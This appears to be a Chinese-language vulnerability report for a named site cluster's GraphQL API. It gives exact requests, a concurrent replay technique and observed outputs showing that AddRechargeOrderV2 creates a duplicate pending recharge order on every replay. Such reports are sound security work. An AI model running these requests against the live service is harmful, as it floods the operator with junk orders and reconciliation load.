# dsyule 站群 /APIV2/GraphQL AddRechargeOrderV2 无幂等（重放/并发各落一笔 PROCESSING 单）

## 0. 前置条件

- 任一有效会员 `authorization` token（自建账号即可，余额 0 也行）。
- 目标网关 `gateway_code` 处于可选状态：先 `Query OptionRechargeGateway(is_active:True)` 或 `Options.recharge_gateway` 列网关码（本例 `alphaUsdtTrcontrol channel0`）。
- **必须直连**：`curl --noproxy '*'` 或 `requests.Session().trust_env = False`。该站群经平台录制代理会 SSL EOF/串台 → 最常见的假阴性来源。
- 只需新建订单，**不需要实际支付**（不要付款）。
- 端点统一：

```
POST https://<graphql_host>/APIV2/GraphQL?l=zh-cn&pf=web&udid=<任意串>
Content-Type: application/json
Connection: keep-alive
authorization: <会员 token>
```

## 1. 基线：余额与充值单为空

```graphql
query{ User{ id user_balance(product_id:Enum1)
  personal_recharge_record(start_time:"2026-11-19 00:00:00",end_time:"2026-11-19 23:59:59",page:1,rows_per_page:10){
    page_data{ total }
    record{ recharge_id recharge_amount recharge_status create_time } } } }
```

期望：`{"data":{"User":{"id":<uid>,"user_balance":0,"personal_recharge_record":{"page_data":{"total":0}}}}}`

## 2. 并发 2 路同报文建单（barrier 同步发出）

```graphql
mutation($i:AddRechargeOrderInputObj!){ AddRechargeOrderV2(input:$i){ status type msg count_down_second amount } }
```

variables：

```json
{"i":{"recharge_product":"Enum1",
      "gateway_code":"alphaUsdtTrcontrol channel0",
      "recharge_amount":1,
      "request_domain_name":"<graphql_host>"}}
```

实测：两发均 **HTTP 500，Content-Length: 0，响应体为空**（客户端视角全是失败）。

## 3. 回读（关键：500 不代表没落单）

同一 query（步骤 1）回读：

```json
{"total":2,"record":[
  {"recharge_id":"MMQFRVK","recharge_amount":"1","recharge_status":"PROCESSING","create_time":"2026-11-19 19:15:35"},
  {"recharge_id":"LCGLXKJ","recharge_amount":"1","recharge_status":"PROCESSING","create_time":"2026-11-19 19:15:35"}]}
```

两发 500 各落了一笔**独立**订单（两条同时间戳，说明并发窗口内均提交）。

## 4. 原样单发重放 1 次（排除「只有并发才重复」）

同一 body 顺序再打 1 次 → 仍 `HTTP 500` / `len=0`；回读 `total=3`，新增
`{"recharge_id":"ROCILBP","recharge_amount":"1","recharge_status":"PROCESSING","create_time":"2026-11-19 19:16:10"}`。
→ 纯重放同样新建订单，**无幂等键、无去重**。

## 5. 平台自知重复但不阻断

```graphql
query{ r: IsRechargeSameGatewayRepeatV2(gateway_code:"alphaUsdtTrcontrol channel0"){ boolean } }
```

→ `{"data":{"r":{"boolean":true}}}`（平台已认定该网关存在重复待支付单），但步骤 4 仍成功建单。
结论：`IsRechargeSameGatewayRepeatV2` 只服务于前端提示，「同网关单待支付单」**未在服务端强制**。

## 6. 无法撤回，只能自然过期

```graphql
mutation{ CancelRechargeOrderByGatewayV2(input:{gateway_code:"alphaUsdtTrcontrol channel0",reason:"cleanup"}){ success message } }
```

→ `{"errors":[{"message":"该充值管道无需撤单","error_code":10466}]}`，三单保持 PROCESSING 直到自然过期。

## 7. 判据（缺一不可）

1. 基线与回读都在**同一 token、同一端点**上，取 `personal_recharge_record.page_data.total` 与 `recharge_id` 列表。
2. 并发 2 发后 `total` **+2** 且出现两个互不相同的 `recharge_id`；
3. 再原样单发 1 次后 `total` 再 **+1**（证明与并发无关）；
4. 每发响应是 `500` + 空体（副作用已提交、客户端只见失败）——因此**不能凭响应判断是否建单**。
5. 若同报文第 2 次起被拒（回 355 / 10137 / 10466 等）且 `total` 不增 → 「无幂等」不成立。

## 8. 影响的边界（别夸大）

- 本次**未支付**：`user_balance` 0→0、账变 `total=0`，无资金净增；
- 危害面：重复待支付单 / 支付与对账歧义 / 客户端自动重试或用户双击导致的订单洪泛（可被用来刷脏单、放大客服与对账负载）；
- 若结合「未支付单可推进状态」「回调可置已支付」一类缺陷，重复单会进一步放大资金风险 —— 单独本条仅为 medium。

## 9. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 连接重置 / SSL EOF / 空响应但不是 500 JSON | 走了系统或平台代理，必须直连 |
| 建单回 355 或 10137 | 平台级建单封锁 / 银行卡前置门，与幂等无关（另见同族阴性条目） |
| 回 10466「该充值管道无需撤单」 | 该渠道不支持撤单，不是失败 |
| 网关码报错 | `gateway_code` 必须现取（`OptionRechargeGateway(is_active:True)`），不要抄死值 |
| 回读 total 不变 | 检查 `start_time/end_time` 是否覆盖当天、`page/rows_per_page` 是否够 |
